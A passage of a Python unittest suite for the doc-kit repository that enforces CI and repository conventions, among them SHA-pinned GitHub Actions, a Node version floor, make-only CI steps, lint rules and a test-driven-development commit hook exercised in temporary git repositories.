                r"(?m)^\s*-?\s*uses:\s*([^\s@#]+)@(\S+)[ \t]*(#[^\n]*)?$", wf.read_text(encoding="utf-8")
            )
            if not action.startswith("./")
        ]
        for wf, action, ref, comment in uses_of_published_actions:
            where = f"{wf.name}: {action}@{ref}"
            self.assertRegex(ref, r"^[0-9a-f]{40}$", f"{where}: pin the action to a full commit SHA, not a movable tag")
            self.assertRegex(comment or "", r"^# \S+$", f"{where}: say which tag the SHA is, e.g. `# v4`")
            pins.setdefault(action, set()).add((ref, comment))
        self.assertIn("actions/checkout", pins)
        split = {a: sorted(p) for a, p in pins.items() if len(p) > 1}
        self.assertEqual(split, {}, "one action, one pin: bump it in every workflow at once")

    NODE_SECURITY_FLOOR = (26, 15, 0)

    def test_every_workflow_runs_an_exact_node_at_or_above_the_security_floor(self):
        versions = [
            (wf.name, raw.strip("\"'"))
            for wf in sorted((REPO / ".github" / "workflows").glob("*.yml"))
            for raw in re.findall(r"(?m)^\s*node-version:\s*(\S+)", wf.read_text(encoding="utf-8"))
        ]
        self.assertNotEqual(versions, [], "test.yml sets up Node for oxlint, pnpm and the Studio runtime tests")
        floor = ".".join(map(str, self.NODE_SECURITY_FLOOR))
        for name, v in versions:
            m = re.fullmatch(r"(\d+)\.(\d+)\.(\d+)", v)
            self.assertIsNotNone(m, f"{name}: node-version {v} lets setup-node take an older cached build; pin an exact x.y.z")
            self.assertGreaterEqual(tuple(map(int, m.groups())), self.NODE_SECURITY_FLOOR, f"{name}: node-version {v} is below {floor}")

    CI_SETUP_STEPS = {
        "Install pypa/build",
        "Read Rust toolchain version",
        "Install Linux WebKitGTK dependencies",
        "Verify all required CI jobs succeeded",
        "Verify commit is still main HEAD",
        "Wait before retrying Pages deployment",
    }

    @staticmethod
    def _workflow_steps(rel: str) -> list:
        steps, items_at, block_at = [], None, None
        for line in (REPO / rel).read_text(encoding="utf-8").splitlines():
            indent = len(line) - len(line.lstrip())
            if block_at is not None and (not line.strip() or indent > block_at):
                steps[-1]["run"] += line.strip() + "\n"
                continue
            block_at = None
            if not line.strip():
                continue
            if re.fullmatch(r"\s*steps:", line):
                items_at = indent + 2
                continue
            if items_at is not None and indent < items_at:
                items_at = None
            if items_at is None:
                continue
            block_at = record_a_workflow_step_key(steps, items_at, line)
        return steps

    def test_ci_only_calls_make_targets_so_every_check_runs_locally(self):
        make = (REPO / "Makefile").read_text(encoding="utf-8")
        steps = [s for s in self._workflow_steps(".github/workflows/test.yml") if s["run"] is not None]
        self.assertGreater(len(steps), 10)
        self.assertEqual(self.CI_SETUP_STEPS - {s["name"] for s in steps}, set(), "drop setup steps test.yml no longer has")
        checks = [s for s in steps if s["name"] not in self.CI_SETUP_STEPS]
        self.assertGreater(len(checks), 6)
        for step in checks:
            run = step["run"].strip()
            self.assertRegex(
                run, r"^make( [a-z][\w-]*)+( [A-Z_]+=\S+)*$", f"{step['name']}: CI calls make; move the check into the Makefile"
            )
            self.assertEqual(step["name"], run, "a CI step is named after the make command it runs")
            for target in re.findall(r" ([a-z][\w-]*)", run):
                self.assertRegex(make, rf"(?m)^{target}:.*## ", f"{target} is a make target listed by make help")
        self.assertIn("make smoke-installed", [s["run"].strip() for s in checks])
        self.assertTrue(re.search(r"(?m)^ci: [^#]*\bsmoke-installed\b", make), "make ci runs the installed-package smoke test")

    def test_ci_never_cancels_a_main_run_and_skips_rust_for_other_changes(self):
        wf = (REPO / ".github" / "workflows" / "test.yml").read_text(encoding="utf-8")
        self.assertRegex(
            wf,
            r"(?m)^concurrency:\n  group: [^\n]+\n  cancel-in-progress: \$\{\{ github\.ref != 'refs/heads/main' \}\}$",
            "a newer push may cancel a PR run, never a main run: every main commit gets a verdict",
        )
        rust = wf[wf.index("\n  rust-lint:") :]
        head = rust[: rust.index("steps:")]
        self.assertIn("needs: [changes, test]", head, "the cross-OS Rust jobs start only after the Linux test job passes")
        self.assertIn("if: ${{ needs.changes.outputs.rust_os != '[]' }}", head, "Rust jobs skip docs-only changes")
        self.assertIn("os: ${{ fromJSON(needs.changes.outputs.rust_os) }}", head, "make ci-plan picks the runner OSes")
        changes = wf[wf.index("\n  changes:") : wf.index("\n  test:")]
        self.assertIn("run: make ci-plan", changes)
        self.assertFalse(
            "- name: Run benchmark\n" in wf,
            "a benchmark nobody asserts on only spends runner time (test_performance_under_50ms has the threshold)",
        )

    def test_security_md_names_the_report_channel_and_claims_only_what_checks_hold(self):
        sec = (REPO / "SECURITY.md").read_text(encoding="utf-8")
        reporting = sec[sec.index("\n## Reporting a vulnerability\n") :]
        reporting = reporting[: reporting.index("\n## ", 5)]
        self.assertIn("https://github.com/chaudepark/doc-kit/security/advisories/new", reporting, "private vulnerability reporting")

        claim = re.search(r"(?m)^- \*\*No network crates in the shipped desktop builds\*\*:([^\n]*)$", sec)
        self.assertIsNotNone(claim, "SECURITY.md states that the desktop build has no network crates")
        self.assertIn("`python3 desktop/scripts/check-airgap-deps.py`", claim.group(1), "the claim names the check that holds it")
        suites = "".join(p.read_text(encoding="utf-8") for p in (REPO / "tests").glob("test*.py"))
        cited = set(re.findall(r"`(?:test\w*\.py::)?(Test\w+|test_\w+)`", sec))
        self.assertGreater(len(cited), 10)
        self.assertEqual(
            {t for t in cited if not re.search(rf"\b(?:def|class) {t}\(", suites)}, set(), "SECURITY.md cites a test that does not exist"
        )
        for path in re.findall(r"`((?:crates|desktop|doc_kit|tests)/[\w./-]+)`", sec):
            self.assertTrue((REPO / path).exists(), f"SECURITY.md names {path}, which does not exist")

    def test_release_workflow_runs_only_for_a_tag_a_published_release_or_by_hand(self):
        wf = (REPO / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        on = wf[wf.index("\non:\n") : wf.index("\npermissions:")]
        self.assertEqual(
            on.strip(),
            'on:\n  push:\n    tags:\n      - "v*"\n  release:\n    types: [published]\n  workflow_dispatch:',
            "releases are cut by tag; pushing main builds nothing here",
        )
        self.assertNotIn("refs/heads/main' &&", wf, "no job is left waiting for a main push")

    def test_build_backend_floor_reads_the_spdx_license_string(self):
        pyproject = (REPO / "pyproject.toml").read_text(encoding="utf-8")
        self.assertRegex(pyproject, r'(?m)^license = "[^"]+"$', "license is a PEP 639 SPDX string; drop this check if that changes")
        floor = re.search(r'(?m)^requires = \["setuptools>=(\d+)(?:\.\d+)*"\]$', pyproject)
        self.assertIsNotNone(floor, "[build-system] requires names a setuptools lower bound")
        self.assertGreaterEqual(int(floor.group(1)), 77, "an SPDX license string needs setuptools>=77 (PEP 639)")

    def test_make_ci_runs_the_suites_on_the_oldest_supported_python(self):
        floor = re.search(r'(?m)^requires-python = ">=(\d+\.\d+)"$', (REPO / "pyproject.toml").read_text(encoding="utf-8")).group(1)
        make = (REPO / "Makefile").read_text(encoding="utf-8")
        self.assertTrue(re.search(r"(?m)^ci: [^#]*\btest-py-floor\b", make), "make ci runs the suites on the floor Python too")
        self.assertTrue(f"PYTHON_FLOOR := {floor}" in make, f"Makefile's PYTHON_FLOOR follows requires-python >={floor}")

    def test_tauri_cli_version_agrees_everywhere(self):
        read = lambda rel: (REPO / rel).read_text(encoding="utf-8")  # noqa: E731
        tauri = re.search(r'(?m)^  TAURI_CLI_VERSION: "(\S+)"$', read(".github/workflows/release.yml")).group(1)
        for rel in ("desktop/README.md",):
            found = set(re.findall(r"tauri-cli --version (\d+\.\d+\.\d+)", read(rel)))
            self.assertTrue(found, f"{rel} no longer names the tauri-cli version; drop this check with it")
            self.assertEqual(found - {tauri}, set(), f"{rel} names a tauri-cli other than release.yml's {tauri}")

    def test_contributing_prerequisites_name_the_linux_packages_ci_installs(self):
        read = lambda rel: (REPO / rel).read_text(encoding="utf-8")  # noqa: E731
        installs = {
            rel: re.search(r"(?m)^\s*sudo apt-get install -y ([^\n]+)$", read(rel)).group(1).split()
            for rel in (".github/workflows/test.yml", ".github/workflows/release.yml")
        }
        ci = installs[".github/workflows/test.yml"]
        self.assertEqual(installs[".github/workflows/release.yml"], ci, "release.yml builds with the packages test.yml lints with")
        contributing = read("CONTRIBUTING.md")
        prereq = contributing[contributing.index("### Prerequisites") : contributing.index("### Local gates")]
        self.assertIn(f"sudo apt-get install {' '.join(ci)}", prereq, "CONTRIBUTING's Linux prerequisites follow test.yml")
        for tool in ("uv python install", "node"):
            self.assertIn(tool, prereq, f"make ci needs {tool}; say so in Prerequisites")

    def test_tdd_gate_table_names_every_implementation_glob_the_gate_judges(self):
        gate = REPO / ".githooks" / "tdd-gate"
        table = subprocess.run([sys.executable, str(gate), "table"], capture_output=True, text=True, check=True).stdout
        self.assertTrue(table.startswith("| Implementation staged | Its test, in the same commit |"), table)
        globs = re.findall(r'^\s*\("([^"]+)", re\.compile', gate.read_text(encoding="utf-8"), re.M)
        self.assertGreater(len(globs), 5)
        self.assertEqual([g for g in globs if f"`{g}`" not in table], [], "CONTRIBUTING points at this table for the whole map")

    def test_every_rule_in_the_index_names_a_check_that_exists(self):
        contributing = (REPO / "CONTRIBUTING.md").read_text(encoding="utf-8")
        section = contributing[contributing.index("## Rules") :]
        section = section[: section.index("\n## ", 4)]
        rows = [r for r in section.splitlines() if r.startswith("| ") and not r.startswith("| Rule") and not r.startswith("| ---")]
        self.assertGreater(len(rows), 10)
        suites = {p.name: p.read_text(encoding="utf-8") for p in (REPO / "tests").glob("test*.py")}
        for row in rows:
            cells = [c.strip() for c in row.strip("|").split("|")]
            self.assertEqual(len(cells), 2, row)
            refs = re.findall(r"`([^`]+)`", cells[1])
            self.assertTrue(refs or cells[1] == "judgment", f"a rule names its check or says judgment: {row}")
            for ref in refs:
                self._assert_the_check_a_rule_names_exists(ref, suites)

    def _assert_the_check_a_rule_names_exists(self, ref: str, suites: dict):
        m = re.fullmatch(r"(test\w*\.py)::(\w+)(?:\.(\w+))?", ref)
        if m:
            src = suites.get(m.group(1), "")
            self.assertIn(f"class {m.group(2)}(", src, ref)
            if m.group(3):
                self.assertIn(f"def {m.group(3)}(", src, ref)
            return
        self.assertTrue((REPO / ref.split()[0].split("::")[0]).exists() or ref.startswith("make "), f"{ref} does not exist")
        if ref.startswith("make "):
            self.assertRegex((REPO / "Makefile").read_text(encoding="utf-8"), rf"(?m)^{re.escape(ref[5:])}:", ref)


class TestCiPlan(unittest.TestCase):
    @staticmethod
    def _plan():
        spec = importlib.util.spec_from_file_location("ci_plan", str(REPO / "scripts" / "ci-plan.py"))
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        return mod

    def test_a_rust_change_runs_every_os_on_a_pull_request_and_leaves_macos_to_pre_push_on_main(self):
        plan = self._plan()
        everywhere = ["ubuntu-22.04", "macos-latest", "windows-latest"]
        self.assertEqual(plan.rust_runner_oses("pull_request", ["crates/dockit-core/src/lib.rs"]), everywhere)
        self.assertEqual(plan.rust_runner_oses("push", ["desktop/src-tauri/src/commands.rs"]), ["ubuntu-22.04", "windows-latest"])
        self.assertEqual(plan.rust_runner_oses("push", ["doc_kit/studio/js/app.js", "README.md"]), ["ubuntu-22.04", "windows-latest"])

    def test_a_change_to_the_ci_plumbing_alone_lints_rust_on_linux_only(self):
        plan = self._plan()
        for event in ("push", "pull_request"):
            self.assertEqual(plan.rust_runner_oses(event, [".github/workflows/test.yml"]), ["ubuntu-22.04"])
            self.assertEqual(plan.rust_runner_oses(event, ["Makefile", "docs/syntax.md"]), ["ubuntu-22.04"])

    def test_docs_and_other_workflows_skip_rust_and_an_unknown_diff_runs_everything(self):
        plan = self._plan()
        self.assertEqual(plan.rust_runner_oses("push", ["docs/syntax.md", ".github/workflows/release.yml", "renovate.json"]), [])
        self.assertEqual(plan.rust_runner_oses("workflow_dispatch", None), ["ubuntu-22.04", "macos-latest", "windows-latest"])
        self.assertEqual(plan.rust_runner_oses("push", None), ["ubuntu-22.04", "macos-latest", "windows-latest"])

    def test_make_ci_plan_is_a_listed_target(self):
        make = (REPO / "Makefile").read_text(encoding="utf-8")
        self.assertRegex(make, r"(?m)^ci-plan: .*## .+\n\t\$\(PYTHON\) scripts/ci-plan\.py$")

    def test_renovate_batches_updates_into_few_weekly_pull_requests(self):
        renovate = json.loads((REPO / "renovate.json").read_text(encoding="utf-8"))
        self.assertTrue(renovate.get("schedule"), "updates arrive on a schedule, not one PR per release")
        self.assertLessEqual(renovate.get("prConcurrentLimit", 99), 3)
        groups = {rule.get("groupName") for rule in renovate["packageRules"]}
        self.assertIn("GitHub Actions", groups)
        self.assertIn("dev tools", groups)


class TestMakeTargets(unittest.TestCase):
    @staticmethod
    def _load(name: str):
        spec = importlib.util.spec_from_file_location(name.replace("-", "_"), str(REPO / "scripts" / f"{name}.py"))
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        return mod

    @staticmethod
    def _git_env() -> dict:
        env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
        env.update(GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_SYSTEM=os.devnull)
        return env

    def test_check_drift_fails_only_for_what_the_build_changed(self):
        script = REPO / "scripts" / "check-drift.py"
        with tempfile.TemporaryDirectory() as td:
            repo = pathlib.Path(td)
            (repo / "built.css").write_text("a\n", encoding="utf-8")
            (repo / "notes.md").write_text("mine\n", encoding="utf-8")
            for args in (["init", "-q"], ["add", "."], ["-c", "commit.gpgsign=false", "commit", "-q", "-m", "chore: start"]):
                subprocess.run(["git", "-c", "user.email=t@t", "-c", "user.name=t", *args], cwd=repo, check=True, env=self._git_env())
            (repo / "notes.md").write_text("my uncommitted edit\n", encoding="utf-8")
            (repo / "draft.md").write_text("untracked\n", encoding="utf-8")

            def drift(build: str) -> subprocess.CompletedProcess:
                cmd = [sys.executable, str(script), "sh", "-c", build]
                return subprocess.run(cmd, cwd=repo, capture_output=True, text=True, env=self._git_env())

            r = drift("echo a > built.css")
            self.assertEqual(r.returncode, 0, "a build that changes nothing passes, whatever else is uncommitted: " + r.stderr)
            for build, path in (
                ("echo b > built.css", "built.css"),
                ("echo new > stray.txt", "stray.txt"),
                ("echo more >> draft.md", "draft.md"),
                ("rm notes.md", "notes.md"),
            ):
                r = drift(build)
                self.assertEqual(r.returncode, 1, build)
                self.assertIn(path, r.stderr, build)
                subprocess.run(["git", "checkout", "-q", "--", "built.css"], cwd=repo, env=self._git_env())
                (repo / "stray.txt").unlink(missing_ok=True)
                (repo / "notes.md").write_text("my uncommitted edit\n", encoding="utf-8")
                (repo / "draft.md").write_text("untracked\n", encoding="utf-8")
            self.assertEqual(drift("exit 3").returncode, 3, "a failing build fails the check with its own code")
        make = (REPO / "Makefile").read_text(encoding="utf-8")
        self.assertRegex(make, r"(?m)^check-drift:.*\n\t\$\(PYTHON\) scripts/check-drift\.py \$\(MAKE\) [^\n]*build$")

    def test_smoke_installed_picks_a_build_frontend_and_checks_what_the_dists_ship(self):
        mod = self._load("smoke-installed")
        out = pathlib.Path("out")
        self.assertEqual(mod.build_command(out, "/bin/uv", False)[:2], ["/bin/uv", "build"])
        self.assertEqual(mod.build_command(out, None, True)[1:3], ["-m", "build"])
        with self.assertRaises(SystemExit) as cm:
            mod.build_command(out, None, False)
        self.assertIn("uv", str(cm.exception.code))
        self.assertIn("pip install build", str(cm.exception.code))
        with tempfile.TemporaryDirectory() as td:
            dist = pathlib.Path(td)
            write_a_wheel_holding(dist / "doc_kit-1.0.0-py3-none-any.whl", mod.WHEEL_HAS)
            write_an_sdist_holding(dist / "doc_kit-1.0.0.tar.gz", "doc_kit-1.0.0", (*mod.SDIST_HAS, "/.githooks/pre-commit"))
            self.assertEqual(mod.dist_problems(dist), ["sdist ships /.githooks/"])
            (dist / "doc_kit-1.0.0.tar.gz").unlink()
            self.assertIn("one wheel and one sdist", mod.dist_problems(dist)[0])
        make = (REPO / "Makefile").read_text(encoding="utf-8")
        self.assertRegex(make, r"(?m)^smoke-installed: .*## .+\n\t\$\(PYTHON\) scripts/smoke-installed\.py")

    def test_dev_tools_come_from_the_lockfiles(self):
        make = (REPO / "Makefile").read_text(encoding="utf-8")
        pyproject = (REPO / "pyproject.toml").read_text(encoding="utf-8")
        package = json.loads((REPO / "package.json").read_text(encoding="utf-8"))
        self.assertNotRegex(make, r"\b(uvx|npx)\b|@\d+\.\d+", "the lockfiles pin the tools, not the Makefile")
        self.assertRegex(make, r"(?m)^setup: deps\b")
        self.assertRegex(make, r"(?m)^deps: .*## .+\n\tuv sync --locked --only-group dev\b.*\n\tpnpm install --frozen-lockfile$")
        self.assertRegex(make, r"(?m)^UV_RUN := uv run --locked --only-group dev\b")
        self.assertRegex(make, r"(?m)^lint-py: .*\n\t\$\(UV_RUN\) ruff check\b")
        self.assertRegex(package["packageManager"], r"^pnpm@\d+\.\d+\.\d+$")
        dev_group = re.search(r"(?ms)^\[dependency-groups\]\ndev = \[(.*?)\]$", pyproject).group(1)
        uv_lock = (REPO / "uv.lock").read_text(encoding="utf-8")
        for tool in ("ruff", "uncomment"):
            self.assertIn(f'"{tool}==', dev_group)
            self.assertIn(f'name = "{tool}"', uv_lock)
        pnpm_lock = (REPO / "pnpm-lock.yaml").read_text(encoding="utf-8")
        for tool in package["devDependencies"]:
            self.assertIn(f"  {tool}:", pnpm_lock)
        self.assertIn("node_modules/", (REPO / ".gitignore").read_text(encoding="utf-8").splitlines())

    @unittest.skipUnless(shutil.which("uv"), "uv is not installed")
    def test_uv_lock_holds_without_anyones_personal_uv_config(self):
        with tempfile.TemporaryDirectory() as empty_config_home:
            env = {**os.environ, "XDG_CONFIG_HOME": empty_config_home}
            env.pop("UV_EXCLUDE_NEWER", None)
            result = subprocess.run(["uv", "lock", "--check"], cwd=REPO, env=env, capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stderr)


class TestFlatCommentFreeCode(unittest.TestCase):
    OXLINT = REPO / "node_modules" / ".bin" / "oxlint"
    COMMENTED_PYTHON = (
        "#!/usr/bin/env python3\n"
        "# -*- coding: utf-8 -*-\n"
        '"""Docstring."""\n'
        "import os  # noqa: F401\n"
        "count = 0  # type: int\n"
        "# TODO: kept\n"
        "# FIXME: removed\n"
        "# HACK: removed\n"
        "# XXX: removed\n"
        "# plain\n"
    )
    NESTED_PYTHON = (
        "def drain(values):\n"
        "    for value in values:\n"
        "        if value:\n"
        "            while value:\n"
        "                value -= 1\n"
        "    return 0\n\n\n"
        "def sign(value):\n"
        "    if value:\n"
        "        return 1\n"
        "    else:\n"
        "        return 0\n"
    )
    NESTED_JS = (
        "function drain(values) { for (const v of values) { if (v) { while (v) { break; } } } return 0; }\n"
        "function sign(v) { if (v) { return 1; } else { return 0; } }\n"
        "function pick(a, b) { if (a) { return 1; } else { if (b) { return 2; } } return 3; }\n"
    )

    def _uv_run(self, cwd: pathlib.Path, *argv: str) -> subprocess.CompletedProcess:
        if shutil.which("uv") is None:
            self.skipTest("uv runs the Python dev tools (make deps)")
        command = ["uv", "run", "--project", str(REPO), "--locked", "--only-group", "dev", "--python", ">=3.11", *argv]
        return subprocess.run(command, cwd=cwd, capture_output=True, text=True, timeout=300)

    def test_lint_comments_keeps_only_todo_and_machine_directives(self):
        make = (REPO / "Makefile").read_text(encoding="utf-8")
        self.assertRegex(make, r"(?m)^lint-comments: .*## .+\n\t\$\(UV_RUN\) uncomment --check \$\(COMMENT_SCOPE\) \.$")
        self.assertRegex(make, r"(?m)^COMMENT_SCOPE \?=$")
        self.assertRegex(make, r"(?m)^lint: [^#]*\blint-comments\b")
        escape_hatch = "~" + "keep"
        marked = subprocess.run(["git", "grep", "-l", "-F", escape_hatch], cwd=REPO, capture_output=True, text=True).stdout.split()
        self.assertEqual(marked, [], "a comment is removed, not marked to stay")
        with tempfile.TemporaryDirectory() as td:
            root = pathlib.Path(td)
            shutil.copy(REPO / ".uncomment.toml", root)
            (root / "dockit").write_text(self.COMMENTED_PYTHON, encoding="utf-8")
            (root / "Makefile").write_text("help: ## Show help\n\t@echo help\n# plain\n", encoding="utf-8")
            (root / "app.js").write_text("// plain\n// TODO: kept\n// oxlint-disable-next-line max-depth\nconst a = 1;\n", encoding="utf-8")
            r = self._uv_run(root, "uncomment", "--check", "--format", "json", ".")
        self.assertEqual(r.returncode, 1, r.stderr)
        flagged = {(v["path"], v["excerpt"]) for v in json.loads(r.stdout)["violations"]}
        expected = {("dockit", text) for text in ('"""Docstring."""', "# FIXME: removed", "# HACK: removed", "# XXX: removed", "# plain")}
        self.assertEqual(flagged, expected | {("Makefile", "# plain"), ("app.js", "// plain")})

    def test_nesting_and_else_after_return_are_errors_in_every_language(self):
        pyproject = (REPO / "pyproject.toml").read_text(encoding="utf-8")
        select = re.search(r"(?m)^select = \[(.*)\]$", pyproject).group(1)
        for rule in ("RET505", "RET506", "RET507", "RET508", "SIM102", "SIM108", "PLR5501", "PLR1702", "C901", "PLR0912"):
            self.assertIn(f'"{rule}"', select)
        self.assertIn("explicit-preview-rules = true", pyproject, "preview turns on PLR1702 alone")
        ceilings = {"max-nested-blocks": 2, "max-branches": 8, "max-complexity": 8}
        found = {key: int(re.search(rf"(?m)^{key} = (\d+)$", pyproject).group(1)) for key in ceilings}
        self.assertEqual({k: v for k, v in found.items() if v > ceilings[k]}, {})
        oxlint = json.loads((REPO / ".oxlintrc.json").read_text(encoding="utf-8"))["rules"]
        self.assertLessEqual(oxlint["max-depth"][1]["max"], 2)
        self.assertLessEqual(oxlint["max-nested-callbacks"][1]["max"], 2)
        self.assertLessEqual(oxlint["complexity"][1]["max"], 8)
        self.assertEqual(oxlint["no-else-return"], ["error", {"allowElseIf": False}])
        self.assertEqual(oxlint["no-lonely-if"], "error")
        cargo = (REPO / "Cargo.toml").read_text(encoding="utf-8")
        for lint in (
            "excessive_nesting",
            "cognitive_complexity",
            "collapsible_if",
            "collapsible_else_if",
            "redundant_else",
            "needless_else",
        ):
            self.assertRegex(cargo, rf'(?m)^{lint} = "deny"$')
        clippy = (REPO / "clippy.toml").read_text(encoding="utf-8")
        self.assertLessEqual(int(re.search(r"(?m)^excessive-nesting-threshold = (\d+)$", clippy).group(1)), 3)
        self.assertLessEqual(int(re.search(r"(?m)^cognitive-complexity-threshold = (\d+)$", clippy).group(1)), 10)

    def test_ruff_flags_deep_nesting_and_else_after_return(self):
        with tempfile.TemporaryDirectory() as td:
            (pathlib.Path(td) / "nested.py").write_text(self.NESTED_PYTHON, encoding="utf-8")
            argv = ("ruff", "check", "--no-cache", "--config", str(REPO / "pyproject.toml"), "--output-format", "json", "nested.py")
            r = self._uv_run(pathlib.Path(td), *argv)
        self.assertEqual({d["code"] for d in json.loads(r.stdout)}, {"PLR1702", "RET505"}, r.stderr)

    def test_oxlint_flags_deep_nesting_else_after_return_and_lonely_if(self):
        make = (REPO / "Makefile").read_text(encoding="utf-8")
        self.assertRegex(make, r"(?m)^lint-js: .*## .+\n(\t.*\n)*\t\$\(OXLINT\) --deny-warnings \$\(JS_FILES\)$")
        if not self.OXLINT.exists():
            self.skipTest("make deps installs oxlint")
        with tempfile.TemporaryDirectory() as td:
            (pathlib.Path(td) / "nested.js").write_text(self.NESTED_JS, encoding="utf-8")
            argv = [str(self.OXLINT), "-c", str(REPO / ".oxlintrc.json"), "-f", "json", "nested.js"]
            r = subprocess.run(argv, cwd=td, capture_output=True, text=True, timeout=120)
        codes = {d["code"] for d in json.loads(r.stdout)["diagnostics"]}
        self.assertEqual(codes, {"eslint(max-depth)", "eslint(no-else-return)", "eslint(no-lonely-if)"})

    def test_pre_commit_and_ci_run_the_same_gates(self):
        pre = (REPO / ".githooks" / "pre-commit").read_text(encoding="utf-8")
        self.assertIn("make lint-comments COMMENT_SCOPE=--staged", pre)
        self.assertIn('make lint-py PY_FILES="$PY_STAGED"', pre)
        self.assertIn('make lint-js JS_FILES="$JS_STAGED"', pre)
        runs = {s["run"].strip() for s in TestRepositoryContracts._workflow_steps(".github/workflows/test.yml") if s["run"]}
        self.assertLessEqual({"make lint-comments", "make lint-py", "make lint-js"}, runs)


class TestTddGate(unittest.TestCase):
    GATE = REPO / ".githooks" / "tdd-gate"
    RUST = "crates/dockit-core/src/scope.rs"
    RUST_SRC = "pub fn f() -> u8 {\n    1\n}\n\n#[cfg(test)]\nmod tests {\n    #[test]\n    fn f_is_one() {\n        assert_eq!(super::f(), 1);\n    }\n}\n"

    def _env(self) -> dict:
        env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
        env.update(
            GIT_AUTHOR_NAME="t",
            GIT_AUTHOR_EMAIL="t@t",
            GIT_COMMITTER_NAME="t",
            GIT_COMMITTER_EMAIL="t@t",
            GIT_CONFIG_GLOBAL=os.devnull,
            GIT_CONFIG_SYSTEM=os.devnull,
        )
        return env

    def _sh(self, repo: pathlib.Path, line: str) -> subprocess.CompletedProcess:
        return subprocess.run(["sh", "-c", line], cwd=repo, env=self._env(), capture_output=True, text=True, timeout=60)

    def _write(self, repo: pathlib.Path, rel: str, text: str) -> None:
        f = repo / rel
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text(text, encoding="utf-8")

    def _touch(self, repo: pathlib.Path, *rels: str) -> None:
        for rel in rels:
            with open(repo / rel, "a", encoding="utf-8") as fh:
                fh.write("\n# changed\n" if not rel.endswith(".rs") else "\n// changed\n")

    def _subject(self, repo: pathlib.Path) -> str:
        return self._sh(repo, "git log -1 --format=%s").stdout.strip()

    def _repo(self, td: str) -> pathlib.Path:
        repo = pathlib.Path(td).resolve()
        files = {
            "skills/doc-kit/scripts/dockit": "#!/usr/bin/env python3\n",
            "doc_kit/cli.py": "# cli\n",
            "doc_kit/assets/enhance.js": "// enhance\n",
            "doc_kit/studio/js/app.js": "// app\n",
            "doc_kit/studio/index.html": "<!doctype html>\n",
            "doc_kit/studio/styles/studio.css": "body {}\n",
            "scripts/release.py": "# release\n",
            "tests/test.py": "# tests\n",
            "tests/test_formats.py": "# format tests\n",
            "tests/spec/01-x.md": "# x\n",
            "docs/syntax.md": "# syntax\n",
            self.RUST: self.RUST_SRC,
        }
        for rel, text in files.items():
            self._write(repo, rel, text)
        self.assertEqual(self._sh(repo, "git init -q -b main && git add -A && git commit -q -m start").returncode, 0)
        hooks = repo / ".git" / "hooks"
        for hook, arg in (("pre-commit", "pre"), ("post-commit", "post")):
            (hooks / hook).write_text(f'#!/bin/sh\nexec "{sys.executable}" "{self.GATE}" {arg}\n', encoding="utf-8")
            (hooks / hook).chmod(0o755)
        return repo

    def test_implementation_without_its_test_is_stopped_and_with_it_committed(self):
        for impl in (
            "skills/doc-kit/scripts/dockit",
            "doc_kit/cli.py",
            "doc_kit/assets/enhance.js",
            "doc_kit/studio/js/app.js",
            "doc_kit/studio/index.html",
            "scripts/release.py",
        ):
            with self.subTest(impl), tempfile.TemporaryDirectory() as td:
                repo = self._repo(td)
                self._touch(repo, impl)
                r = self._sh(repo, f"git commit -q -m x -- {impl}")
                self.assertEqual(r.returncode, 1, r.stderr)
                self.assertIn(f"TDD: implementation staged without its test: {impl}", r.stderr)
                self.assertEqual(self._subject(repo), "start")
                self._touch(repo, "tests/test.py")
                r = self._sh(repo, f"git commit -q -m x -- {impl} tests/test.py")
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertEqual(self._subject(repo), "x")

    def test_any_test_suite_spec_or_fixture_counts_as_the_test_of_the_compilers(self):
        for test in ("tests/test_formats.py", "tests/spec/01-x.md"):
            with self.subTest(test), tempfile.TemporaryDirectory() as td:
                repo = self._repo(td)
                self._touch(repo, "doc_kit/studio/js/app.js", test)
                r = self._sh(repo, f"git commit -q -m x -- doc_kit/studio/js/app.js {test}")
                self.assertEqual(r.returncode, 0, r.stderr)

    def test_only_the_named_paths_are_judged(self):
        with tempfile.TemporaryDirectory() as td:
            repo = self._repo(td)
            self._touch(repo, "doc_kit/studio/js/app.js", "tests/test.py")
            r = self._sh(repo, "git add -- tests/test.py && git commit -q -m x -- doc_kit/studio/js/app.js")
            self.assertEqual(r.returncode, 1, "a test staged but left out of the commit is not the commit's test")
            self.assertEqual(self._subject(repo), "start")

    def test_the_gate_judges_everyone_whatever_the_environment(self):
        for var in ("CLAUDECODE", "DOCKIT_PANE", "ANTIGRAVITY_AGENT"):
            with self.subTest(unset=var), tempfile.TemporaryDirectory() as td:
                repo = self._repo(td)
                self._touch(repo, "doc_kit/studio/js/app.js")
                r = self._sh(repo, f"unset {var}; git commit -q -m x -- doc_kit/studio/js/app.js")
                self.assertEqual(r.returncode, 1, r.stderr)
                self.assertFalse(var in self.GATE.read_text(encoding="utf-8"), f"{var}: the gate knows nothing of one contributor's tools")

    def test_docs_styles_and_deletions_pass(self):
        with tempfile.TemporaryDirectory() as td:
            repo = self._repo(td)
            self._touch(repo, "docs/syntax.md", "doc_kit/studio/styles/studio.css")
            self.assertEqual(self._sh(repo, "git commit -q -m docs -- docs/syntax.md doc_kit/studio/styles/studio.css").returncode, 0)
            r = self._sh(repo, "git rm -q scripts/release.py && git commit -q -m gone -- scripts/release.py")
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertEqual(self._subject(repo), "gone")

    def test_rust_change_needs_a_change_in_its_own_test_module(self):
        with tempfile.TemporaryDirectory() as td:
            repo = self._repo(td)
            self._write(repo, self.RUST, self.RUST_SRC.replace("    1\n}", "    1 + 0\n}", 1))
            r = self._sh(repo, f"git commit -q -m x -- {self.RUST}")
            self.assertEqual(r.returncode, 1, r.stderr)
            self.assertIn("#[cfg(test)]", r.stderr)
            self._write(repo, self.RUST, self.RUST_SRC.replace("    1\n}", "    1 + 0\n}", 1).replace("f_is_one", "f_is_still_one"))
            r = self._sh(repo, f"git commit -q -m x -- {self.RUST}")
            self.assertEqual(r.returncode, 0, r.stderr)

    def test_refactor_mark_allows_no_test_forbids_test_changes_and_is_cleared_after_commit(self):
        with tempfile.TemporaryDirectory() as td:
            repo = self._repo(td)
